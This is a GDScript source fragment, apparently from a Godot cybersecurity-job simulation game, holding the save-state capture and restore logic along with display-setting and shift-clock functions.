		"accounts": accounts.duplicate(true),
		"groups": local_groups.duplicate(true),
		"interfaces": interfaces.duplicate(true),
		"machines": machine_overrides.duplicate(true),
		"custom_hosts": custom_hosts.duplicate(true),
		"acl": acl_overrides.duplicate(true),
		"services": services.duplicate(true),
		"registry": registry.duplicate(true),
		"logons": logon_sessions.duplicate(true),
		"logon_seq": logon_seq,
		"account": session_account,
		"remote_sessions": remote_sessions.duplicate(true),
		"process_runtime": process_runtime.duplicate(true),
		"denials": denial_count,
		"notes": notes,
		"note_seq": note_seq,
		"calc": calc_history,
		"photo_favorites": photo_favorites,
		"shell": {
			"icons_visible": desktop_icons_visible,
			"icon_size": desktop_icon_size,
			"positions": icon_positions.duplicate(true),
			"defaults": file_defaults.duplicate(true),
			"pdf_bookmarks": pdf_bookmarks.duplicate(true),
		},
		"tray": {"vpn": vpn_connected, "network": network_connected, "edr": edr_state},
		"pinned": pinned_apps.duplicate(),
		"recent": recent_files.duplicate(),
		"windows": _capture_windows(),
		"desktops": desktop_names.duplicate(),
		"desktop": desktop_index,
		"notifications_log": notification_log.duplicate(true),
		"notifications_unread": unread_notifications,
		"jobs": jobs.duplicate(true),
		"induction": {"steps": induction_steps.duplicate(true), "done": induction_done, "dismissed": induction_dismissed},
		"learning": learning.duplicate(true),
		"onboarding": onboarding.duplicate(true),
		"engagement": {"id": engagement_id, "seed": engagement_seed},
		"launched": launched_apps.duplicate(),
		"inspected": process_inspected.duplicate(true),
		"failed_accounts": failed_accounts.duplicate(),
		"denied_paths": denied_paths.duplicate(),
	}

func _apply_saved(data: Dictionary) -> void:
	var saved_learning = data.get("learning")
	if typeof(saved_learning) == TYPE_DICTIONARY:
		var restored := _learning_defaults()
		for key in (saved_learning as Dictionary).keys():
			if restored.has(String(key)):
				restored[String(key)] = (saved_learning as Dictionary)[key]
		learning = restored
	var launched = data.get("launched")
	if typeof(launched) == TYPE_ARRAY:
		launched_apps = (launched as Array).duplicate()
	var inspected = data.get("inspected")
	if typeof(inspected) == TYPE_DICTIONARY:
		process_inspected = (inspected as Dictionary).duplicate(true)
	var failed = data.get("failed_accounts")
	if typeof(failed) == TYPE_ARRAY:
		failed_accounts = (failed as Array).duplicate()
	var denied = data.get("denied_paths")
	if typeof(denied) == TYPE_ARRAY:
		denied_paths = (denied as Array).duplicate()
	var forensics_data = data.get("forensics")
	if typeof(forensics_data) == TYPE_DICTIONARY:
		var saved_browser = (forensics_data as Dictionary).get("browser")
		if typeof(saved_browser) == TYPE_ARRAY:
			web_history = (saved_browser as Array).duplicate(true)
		var saved_usb = (forensics_data as Dictionary).get("usb")
		if typeof(saved_usb) == TYPE_ARRAY:
			usb_history = (saved_usb as Array).duplicate(true)
		var saved_deleted = (forensics_data as Dictionary).get("deleted")
		if typeof(saved_deleted) == TYPE_ARRAY:
			deleted_files = (saved_deleted as Array).duplicate(true)
	var shell_data = data.get("shell")
	if typeof(shell_data) == TYPE_DICTIONARY:
		var marks = (shell_data as Dictionary).get("pdf_bookmarks")
		if typeof(marks) == TYPE_DICTIONARY:
			pdf_bookmarks = (marks as Dictionary).duplicate(true)
	var settings: Dictionary = data["settings"] if typeof(data.get("settings")) == TYPE_DICTIONARY else {}
	if settings.has("volume"):
		volume = clampi(int(settings["volume"]), 0, 100)
	if settings.has("brightness"):
		brightness = clampi(int(settings["brightness"]), MIN_BRIGHTNESS, 100)
	if settings.has("night_light"):
		night_light = bool(settings["night_light"])
	if settings.has("notifications"):
		notifications = bool(settings["notifications"])
	if settings.has("display_scale"):
		var scale_text := String(settings["display_scale"])
		display_scale = scale_text if SCALES.has(scale_text) else "100%"
	if settings.has("sound_enabled"):
		sound_enabled = bool(settings["sound_enabled"])
	if settings.has("reduce_motion"):
		reduce_motion = bool(settings["reduce_motion"])
	if settings.has("high_contrast"):
		high_contrast = bool(settings["high_contrast"])
	var saved_onboarding = data.get("onboarding")
	if typeof(saved_onboarding) == TYPE_DICTIONARY:
		onboarding = _merge_onboarding(saved_onboarding)
	var eng = data.get("engagement")
	if typeof(eng) == TYPE_DICTIONARY:
		engagement_id = EngagementCatalog.resolve_id(String((eng as Dictionary).get("id", "")))
		engagement_seed = int((eng as Dictionary).get("seed", 0))
	var recent = data.get("recent")
	if typeof(recent) == TYPE_ARRAY:
		recent_files = []
		for entry in recent:
			var path := String(entry)
			if path != "" and not recent_files.has(path) and recent_files.size() < 12:
				recent_files.append(path)
	var fs = data.get("filesystem")
	if typeof(fs) == TYPE_DICTIONARY and not (fs as Dictionary).is_empty():
		var built: Dictionary = _root.duplicate(true)
		_root = (fs as Dictionary).duplicate(true)
		_merge_fs(_root, built)
		_repath(_root)
	var ev = data.get("evidence")
	if typeof(ev) == TYPE_ARRAY:
		evidence = (ev as Array).duplicate(true)
	_evidence_seq = int(data.get("evidence_seq", evidence.size()))
	var ob = data.get("objectives")
	if typeof(ob) == TYPE_DICTIONARY:
		objectives = (ob as Dictionary).duplicate(true)
	var rv = data.get("reviewed")
	if typeof(rv) == TYPE_DICTIONARY:
		reviewed_vulns = (rv as Dictionary).duplicate(true)
	_report_submitted = bool(data.get("report_submitted", false))
	_report_bundle = String(data.get("report_bundle", ""))
	var review = data.get("report_review")
	if typeof(review) == TYPE_DICTIONARY:
		_report_review = (review as Dictionary).duplicate(true)
	var case_data = data.get("case")
	if typeof(case_data) == TYPE_DICTIONARY:
		case_steps = (case_data as Dictionary).duplicate(true)
	var casefile_data = data.get("casefile")
	if typeof(casefile_data) == TYPE_DICTIONARY:
		var saved_notes = (casefile_data as Dictionary).get("notes")
		if typeof(saved_notes) == TYPE_ARRAY:
			casefile_notes = (saved_notes as Array).duplicate(true)
		_casefile_seq = int((casefile_data as Dictionary).get("seq", casefile_notes.size()))
	var terminal_data = data.get("terminal")
	if typeof(terminal_data) == TYPE_DICTIONARY:
		var saved_history = (terminal_data as Dictionary).get("history")
		if typeof(saved_history) == TYPE_ARRAY:
			terminal_history = (saved_history as Array).duplicate()
	var topology_data = data.get("topology")
	if typeof(topology_data) == TYPE_DICTIONARY:
		var found = (topology_data as Dictionary).get("discovered")
		if typeof(found) == TYPE_ARRAY:
			discovered_ips = (found as Array).duplicate()
	var domain_data = data.get("domain")
	if typeof(domain_data) == TYPE_DICTIONARY:
		var saved_domain: Dictionary = domain_data
		if typeof(saved_domain.get("groups")) == TYPE_ARRAY and not (saved_domain["groups"] as Array).is_empty():
			domain_groups = (saved_domain["groups"] as Array).duplicate(true)
		if typeof(saved_domain.get("users")) == TYPE_ARRAY and not (saved_domain["users"] as Array).is_empty():
			domain_users = (saved_domain["users"] as Array).duplicate(true)
		if typeof(saved_domain.get("ous")) == TYPE_ARRAY and not (saved_domain["ous"] as Array).is_empty():
			domain_ous = (saved_domain["ous"] as Array).duplicate(true)
		if typeof(saved_domain.get("policies")) == TYPE_ARRAY and not (saved_domain["policies"] as Array).is_empty():
			group_policies = (saved_domain["policies"] as Array).duplicate(true)
		if typeof(saved_domain.get("shares")) == TYPE_ARRAY and not (saved_domain["shares"] as Array).is_empty():
			shares = (saved_domain["shares"] as Array).duplicate(true)
		if typeof(saved_domain.get("drives")) == TYPE_ARRAY:
			drive_mappings = (saved_domain["drives"] as Array).duplicate(true)
		if typeof(saved_domain.get("sessions")) == TYPE_ARRAY:
			share_sessions = (saved_domain["sessions"] as Array).duplicate(true)
		share_seq = int(saved_domain.get("seq", 0))
		if typeof(saved_domain.get("password")) == TYPE_DICTIONARY:
			password_policy = (saved_domain["password"] as Dictionary).duplicate(true)
	var soc_data = data.get("soc")
	if typeof(soc_data) == TYPE_DICTIONARY:
		var soc: Dictionary = soc_data
		var status_map = soc.get("status")
		if typeof(status_map) == TYPE_DICTIONARY:
			alert_status = (status_map as Dictionary).duplicate(true)
		var owner_map = soc.get("owner")
		if typeof(owner_map) == TYPE_DICTIONARY:
			alert_owner = (owner_map as Dictionary).duplicate(true)
		var blocked = soc.get("blocked")
		if typeof(blocked) == TYPE_ARRAY:
			blocked_ips = (blocked as Array).duplicate()
		var isolated = soc.get("isolated")
		if typeof(isolated) == TYPE_ARRAY:
			isolated_hosts = (isolated as Array).duplicate()
		var contained = soc.get("log")
		if typeof(contained) == TYPE_ARRAY:
			containment_log = (contained as Array).duplicate(true)
		var checks = soc.get("checks")
		if typeof(checks) == TYPE_DICTIONARY:
			vuln_checks = (checks as Dictionary).duplicate(true)
	var saved_detection = data.get("detection")
	if typeof(saved_detection) == TYPE_ARRAY and not (saved_detection as Array).is_empty():
		var rules: Array = []
		for raw in (saved_detection as Array):
			if typeof(raw) == TYPE_DICTIONARY:
				rules.append((raw as Dictionary).duplicate(true))
		if not rules.is_empty():
			detection_rules = rules
	var backup_data = data.get("backup")
	if typeof(backup_data) == TYPE_DICTIONARY:
		var saved_backup: Dictionary = backup_data
		var saved_jobs = saved_backup.get("jobs")
		if typeof(saved_jobs) == TYPE_ARRAY and not (saved_jobs as Array).is_empty():
			backup_jobs = (saved_jobs as Array).duplicate(true)
			_backup_ready = true
		var saved_encrypted = saved_backup.get("encrypted")
		if typeof(saved_encrypted) == TYPE_ARRAY:
			encrypted_paths = (saved_encrypted as Array).duplicate()
		ransomware_applied = bool(saved_backup.get("applied", false))
	var cloud_data = data.get("cloud")
	if typeof(cloud_data) == TYPE_DICTIONARY:
		var saved_cloud: Dictionary = cloud_data
		var saved_assets = saved_cloud.get("assets")
		if typeof(saved_assets) == TYPE_DICTIONARY and not (saved_assets as Dictionary).is_empty():
			cloud = (saved_assets as Dictionary).duplicate(true)
			_cloud_ready = true
		var saved_fixes = saved_cloud.get("fixes")
		if typeof(saved_fixes) == TYPE_DICTIONARY:
			cloud_fixes = (saved_fixes as Dictionary).duplicate(true)
	var saved_pack_events = data.get("incident_events")
	if typeof(saved_pack_events) == TYPE_ARRAY and not (saved_pack_events as Array).is_empty():
		# The pack owns the event list, the save owns which ones already ran, so
		# a pack that gained an event after the save still carries it.
		var fired_ids: Dictionary = {}
		for raw in (saved_pack_events as Array):
			if typeof(raw) == TYPE_DICTIONARY:
				var saved_event: Dictionary = raw
				if bool(saved_event.get("fired", false)):
					fired_ids[String(saved_event.get("id", ""))] = true
		_build_incident_events()
		for raw in incident_events:
			var event: Dictionary = raw
			if fired_ids.has(String(event.get("id", ""))):
				event["fired"] = true
	_index_alerts()
	var saved_rules = data.get("firewall")
	if typeof(saved_rules) == TYPE_ARRAY and not (saved_rules as Array).is_empty():
		var rules: Array = (saved_rules as Array).duplicate(true)
		# Keep any rule this build added after the save was written.
		var known := {}
		for raw in rules:
			known[String((raw as Dictionary).get("id", ""))] = true
		_build_firewall()
		for raw in firewall_rules:
			if not known.has(String((raw as Dictionary).get("id", ""))):
				rules.append((raw as Dictionary).duplicate(true))
		firewall_rules = rules
	var saved_campaign = data.get("campaign")
	if typeof(saved_campaign) == TYPE_DICTIONARY:
		campaign = (saved_campaign as Dictionary).duplicate(true)
	var saved_tasks = data.get("schedule")
	if typeof(saved_tasks) == TYPE_ARRAY and not (saved_tasks as Array).is_empty():
		scheduled_tasks = (saved_tasks as Array).duplicate(true)
	var cr = data.get("career")
	if typeof(cr) == TYPE_DICTIONARY and not (cr as Dictionary).is_empty():
		career = (cr as Dictionary).duplicate(true)
	var study = data.get("study")
	if typeof(study) == TYPE_DICTIONARY:
		var topics: Dictionary = (study as Dictionary).duplicate(true)
		for key in study_topics.keys():
			if not topics.has(key):
				topics[key] = study_topics[key].duplicate(true)
		study_topics = topics
	var certs = data.get("certs")
	if typeof(certs) == TYPE_ARRAY:
		var saved_certs: Array = (certs as Array).duplicate(true)
		var have_cert := {}
		for c in saved_certs:
			have_cert[String(c.get("id", ""))] = true
		for c in certifications:
			if not have_cert.has(String(c.get("id", ""))):
				saved_certs.append(c.duplicate(true))
		certifications = saved_certs
	var reviews = data.get("reviews")
	if typeof(reviews) == TYPE_ARRAY:
		career_reviews = (reviews as Array).duplicate(true)
	var news = data.get("announcements")
	if typeof(news) == TYPE_ARRAY:
		var saved_news: Array = (news as Array).duplicate(true)
		var have_news := {}
		for a in saved_news:
			have_news[String(a.get("title", ""))] = true
		for a in announcements:
			if not have_news.has(String(a.get("title", ""))):
				saved_news.append(a.duplicate(true))
		announcements = saved_news
	var ch = data.get("chat")
	if typeof(ch) == TYPE_DICTIONARY:
		var channels: Dictionary = (ch as Dictionary).duplicate(true)
		for key in chat_channels.keys():
			if not channels.has(key):
				channels[key] = chat_channels[key].duplicate(true)
		chat_channels = channels
	chat_sent = int(data.get("chat_sent", 0))
	var ml = data.get("mail")
	if typeof(ml) == TYPE_ARRAY:
		var saved_mail: Array = (ml as Array).duplicate(true)
		var have_mail := {}
		for m in saved_mail:
			have_mail[String(m.get("id", ""))] = true
		for m in mail:
			if not have_mail.has(String(m.get("id", ""))):
				saved_mail.append(m.duplicate(true))
		mail = saved_mail
	var tk = data.get("tasks")
	if typeof(tk) == TYPE_ARRAY:
		tasks = (tk as Array).duplicate(true)
	var wp = data.get("web_pages")
	if typeof(wp) == TYPE_DICTIONARY and not (wp as Dictionary).is_empty():
		var pages: Dictionary = (wp as Dictionary).duplicate(true)
		for key in web_pages.keys():
			if not pages.has(key):
				pages[key] = web_pages[key].duplicate(true)
		web_pages = pages
	var st = data.get("startup")
	if typeof(st) == TYPE_DICTIONARY:
		startup_disabled = (st as Dictionary).duplicate(true)
	var rs = data.get("remote")
	if typeof(rs) == TYPE_DICTIONARY:
		remote_state = {}
		var saved_remote: Dictionary = rs
		for key in saved_remote.keys():
			var entry = saved_remote[key]
			if typeof(entry) != TYPE_DICTIONARY:
				continue
			var root = (entry as Dictionary).get("root")
			if typeof(root) != TYPE_DICTIONARY:
				continue
			var copy: Dictionary = (entry as Dictionary).duplicate(true)
			_repath(copy["root"])
			remote_state[String(key)] = copy
	var ev_log = data.get("events")
	if typeof(ev_log) == TYPE_ARRAY:
		var saved_events: Array = []
		for raw in ev_log:
			if typeof(raw) != TYPE_DICTIONARY:
				continue
			saved_events.append((raw as Dictionary).duplicate(true))
		event_log = saved_events
		event_seq = maxi(int(data.get("event_seq", event_log.size())), event_log.size())
	# Saves written before credentials existed still have to sign in, so missing
	# account fields and nested-group parents fall back to the seeded template.
	var account_templates: Dictionary = {}
	for raw in accounts:
		var seeded: Dictionary = raw
		account_templates[String(seeded["name"])] = seeded.duplicate(true)
	var group_templates: Dictionary = {}
	for raw in local_groups:
		var seeded_group: Dictionary = raw
		group_templates[String(seeded_group["name"])] = seeded_group.duplicate(true)
	var accts = data.get("accounts")
	if typeof(accts) == TYPE_ARRAY and not (accts as Array).is_empty():
		var saved_accounts: Array = []
		for raw in accts:
			if typeof(raw) != TYPE_DICTIONARY:
				continue
			var copy: Dictionary = (raw as Dictionary).duplicate(true)
			var template: Dictionary = account_templates.get(String(copy.get("name", "")), {})
			for key in template.keys():
				if not copy.has(key):
					copy[key] = template[key]
			if String(copy.get("password", "")) == "" and bool(copy.get("enabled", true)):
				copy["password"] = DEFAULT_PASSWORD
			saved_accounts.append(copy)
		if not saved_accounts.is_empty():
			accounts = saved_accounts
	var grps = data.get("groups")
	if typeof(grps) == TYPE_ARRAY and not (grps as Array).is_empty():
		var saved_groups: Array = []
		for raw in grps:
			if typeof(raw) != TYPE_DICTIONARY:
				continue
			var copy: Dictionary = (raw as Dictionary).duplicate(true)
			var template: Dictionary = group_templates.get(String(copy.get("name", "")), {})
			for key in template.keys():
				if not copy.has(key):
					copy[key] = template[key]
			saved_groups.append(copy)
		if not saved_groups.is_empty():
			local_groups = saved_groups
	var ifs = data.get("interfaces")
	if typeof(ifs) == TYPE_ARRAY and not (ifs as Array).is_empty():
		var saved_ifaces: Array = []
		for raw in ifs:
			if typeof(raw) != TYPE_DICTIONARY:
				continue
			saved_ifaces.append((raw as Dictionary).duplicate(true))
		if not saved_ifaces.is_empty():
			interfaces = saved_ifaces
	var machines_saved = data.get("machines")
	if typeof(machines_saved) == TYPE_DICTIONARY:
		machine_overrides = (machines_saved as Dictionary).duplicate(true)
	var custom_saved = data.get("custom_hosts")
	if typeof(custom_saved) == TYPE_ARRAY:
		custom_hosts = (custom_saved as Array).duplicate(true)
		_merge_custom_hosts()
	var acl_saved = data.get("acl")
	if typeof(acl_saved) == TYPE_DICTIONARY:
		acl_overrides = (acl_saved as Dictionary).duplicate(true)
	var svc_saved = data.get("services")
	if typeof(svc_saved) == TYPE_ARRAY:
		for raw in svc_saved:
			if typeof(raw) != TYPE_DICTIONARY:
				continue
			var saved_service: Dictionary = raw
			var live := service_by_name(String(saved_service.get("name", "")))
			if live.is_empty():
				continue
			live["status"] = String(saved_service.get("status", live["status"]))
			live["start"] = String(saved_service.get("start", live["start"]))
			live["restarts"] = int(saved_service.get("restarts", 0))
	var reg_saved = data.get("registry")
	if typeof(reg_saved) == TYPE_DICTIONARY and not (reg_saved as Dictionary).is_empty():
		registry = (reg_saved as Dictionary).duplicate(true)
	var logons_saved = data.get("logons")
	if typeof(logons_saved) == TYPE_ARRAY:
		var saved_logons: Array = []
		for raw in logons_saved:
			if typeof(raw) != TYPE_DICTIONARY:
				continue
			var session: Dictionary = (raw as Dictionary).duplicate(true)
			if String(session.get("account", "")) != "":
				saved_logons.append(session)
		logon_sessions = saved_logons
		logon_seq = maxi(int(data.get("logon_seq", saved_logons.size())), saved_logons.size())
	var saved_account = String(data.get("account", ""))
	if saved_account != "" and not account_by_name(saved_account).is_empty():
		session_account = String(account_by_name(saved_account)["name"])
	var remote_saved = data.get("remote_sessions")
	if typeof(remote_saved) == TYPE_ARRAY:
		var saved_remote_sessions: Array = []
		for raw in remote_saved:
			if typeof(raw) != TYPE_DICTIONARY:
				continue
			var entry: Dictionary = (raw as Dictionary).duplicate(true)
			var ip := String(entry.get("ip", ""))
			if ip != "" and machine_online(ip):
				saved_remote_sessions.append(entry)
		remote_sessions = saved_remote_sessions
	var runtime_saved = data.get("process_runtime")
	if typeof(runtime_saved) == TYPE_DICTIONARY:
		for key in (runtime_saved as Dictionary).keys():
			var saved_runtime = (runtime_saved as Dictionary)[key]
			if typeof(saved_runtime) != TYPE_DICTIONARY:
				continue
			process_runtime[int(key)] = (saved_runtime as Dictionary).duplicate(true)
	var denials_saved = data.get("denials")
	if typeof(denials_saved) == TYPE_INT or typeof(denials_saved) == TYPE_FLOAT:
		denial_count = int(denials_saved)
	if registry_dword(REG_EXPLORER, "NoDesktopIcons", 0) == 1:
		desktop_icons_visible = false
	var nt = data.get("notes")
	if typeof(nt) == TYPE_ARRAY:
		var saved_notes: Array = []
		for n in nt:
			if typeof(n) != TYPE_DICTIONARY:
				continue
			saved_notes.append((n as Dictionary).duplicate(true))
		notes = saved_notes
		note_seq = maxi(int(data.get("note_seq", notes.size())), notes.size())
		trim_notes()
	var calc_data = data.get("calc")
	if typeof(calc_data) == TYPE_ARRAY:
		var saved_calc: Array = []
		for line in calc_data:
			if typeof(line) == TYPE_STRING:
				saved_calc.append(String(line))
		calc_history = saved_calc
	var pf = data.get("photo_favorites")
	if typeof(pf) == TYPE_DICTIONARY:
		photo_favorites = (pf as Dictionary).duplicate(true)
	var shell = data.get("shell")
	if typeof(shell) == TYPE_DICTIONARY:
		var saved_shell: Dictionary = shell
		desktop_icons_visible = bool(saved_shell.get("icons_visible", true))
		var size_text := String(saved_shell.get("icon_size", "medium"))
		desktop_icon_size = size_text if ICON_SIZES.has(size_text) else "medium"
		var spots = saved_shell.get("positions")
		if typeof(spots) == TYPE_DICTIONARY:
			icon_positions = (spots as Dictionary).duplicate(true)
		var defaults = saved_shell.get("defaults")
		if typeof(defaults) == TYPE_DICTIONARY:
			file_defaults = (defaults as Dictionary).duplicate(true)
	var tray = data.get("tray")
	if typeof(tray) == TYPE_DICTIONARY:
		var saved_tray: Dictionary = tray
		vpn_connected = bool(saved_tray.get("vpn", true))
		network_connected = bool(saved_tray.get("network", true))
		var edr := String(saved_tray.get("edr", "Protected"))
		edr_state = edr
	var pins = data.get("pinned")
	if typeof(pins) == TYPE_ARRAY:
		var cleaned: Array = []
		for id in pins:
			var key := String(id)
			if key != "" and not _app_by_id(key).is_empty() and not cleaned.has(key):
				cleaned.append(key)
		pinned_apps = cleaned
	var wins = data.get("windows")
	if typeof(wins) == TYPE_ARRAY:
		var entries: Array = []
		for entry in wins:
			if typeof(entry) != TYPE_DICTIONARY:
				continue
			var copy: Dictionary = (entry as Dictionary).duplicate(true)
			if String(copy.get("app", "")) != "":
				entries.append(copy)
		window_session = entries
	var new_log = data.get("notifications_log")
	if typeof(new_log) == TYPE_ARRAY:
		var saved_log: Array = (new_log as Array).duplicate(true)
		if saved_log.size() > 40:
			saved_log = saved_log.slice(0, 40)
		notification_log = saved_log
	unread_notifications = clampi(int(data.get("notifications_unread", 0)), 0, 99)
	var saved_jobs = data.get("jobs")
	if typeof(saved_jobs) == TYPE_ARRAY:
		jobs = (saved_jobs as Array).duplicate(true)
	var names = data.get("desktops")
	if typeof(names) == TYPE_ARRAY:
		var saved_names: Array = (names as Array).duplicate()
		if not saved_names.is_empty():
			desktop_names = saved_names
	desktop_index = maxi(0, int(data.get("desktop", 0)))
	var induction = data.get("induction")
	if typeof(induction) == TYPE_DICTIONARY:
		var saved_induction: Dictionary = induction
		var saved_steps = saved_induction.get("steps")
		induction_steps = (saved_steps as Dictionary).duplicate(true) if typeof(saved_steps) == TYPE_DICTIONARY else {}
		induction_done = bool(saved_induction.get("done", false))
		induction_dismissed = bool(saved_induction.get("dismissed", false))
	else:
		# Saves written before the first-day tour existed should not replay it.
		induction_done = true
	var sh = data.get("shift")
	if typeof(sh) == TYPE_DICTIONARY:
		var saved_shift: Dictionary = sh
		shift_day = maxi(1, int(saved_shift.get("day", 1)))
		shift_minutes = clampf(float(saved_shift.get("minutes", 0.0)), 0.0, float(SHIFT_LENGTH_MIN))
		_shift_accum = 0.0
		_shift_warned = shift_minutes >= float(SHIFT_LENGTH_MIN - SHIFT_WARN_MIN)

func set_volume(value: int) -> void:
	volume = clampi(value, 0, 100)
	settings_changed.emit()

func set_brightness(value: int) -> void:
	brightness = clampi(value, MIN_BRIGHTNESS, 100)
	settings_changed.emit()

func set_night_light(on: bool) -> void:
	night_light = on
	settings_changed.emit()

func set_notifications(on: bool) -> void:
	notifications = on
	settings_changed.emit()

func set_sound_enabled(on: bool) -> void:
	sound_enabled = on
	settings_changed.emit()
	save_if_changed()

func set_reduce_motion(on: bool) -> void:
	reduce_motion = on
	settings_changed.emit()
	save_if_changed()

func set_high_contrast(on: bool) -> void:
	high_contrast = on
	settings_changed.emit()
	save_if_changed()

func set_display_scale(text: String) -> void:
	display_scale = text if SCALES.has(text) else "100%"
	apply_display()
	settings_changed.emit()

func apply_display() -> void:
	var factor := 1.0
	if display_scale == "125%":
		factor = 1.25
	elif display_scale == "150%":
		factor = 1.5
	var w := get_window()
	if w != null:
		w.content_scale_factor = factor

func shift_over() -> bool:
	# Sandbox has no shift to end: experiments do not run on a mission clock.
	if is_sandbox():
		return false
	return shift_minutes >= float(SHIFT_LENGTH_MIN)

func shift_remaining_minutes() -> int:
	return maxi(0, SHIFT_LENGTH_MIN - int(shift_minutes))

func shift_remaining_text() -> String:
	var left := shift_remaining_minutes()
	var hours := left / 60
	var minutes := left % 60
	if hours <= 0:
		return "%dm" % minutes
	return "%dh %02dm" % [hours, minutes]

func shift_clock_text() -> String:
	var total := SHIFT_START_MIN + int(shift_minutes)
	return "%02d:%02d" % [total / 60, total % 60]

func tick_shift(delta: float) -> void:
	if not session_ready or shift_over():
		return
	_shift_accum += delta
	while _shift_accum >= SHIFT_SECONDS_PER_MINUTE and not shift_over():
		_shift_accum -= SHIFT_SECONDS_PER_MINUTE
		var before := shift_minutes
		shift_minutes = minf(shift_minutes + 1.0, float(SHIFT_LENGTH_MIN))
		if not _shift_warned and before < float(SHIFT_LENGTH_MIN - SHIFT_WARN_MIN) and shift_minutes >= float(SHIFT_LENGTH_MIN - SHIFT_WARN_MIN):
			_shift_warned = true
			notify("One hour left in your shift.")
	advance_campaign()
	# A pack event may wait for the clock, so the minute that just ticked is the
	# condition it is tested against.
	_check_incident_events("time", {})
	if shift_over():
		shift_ended.emit()
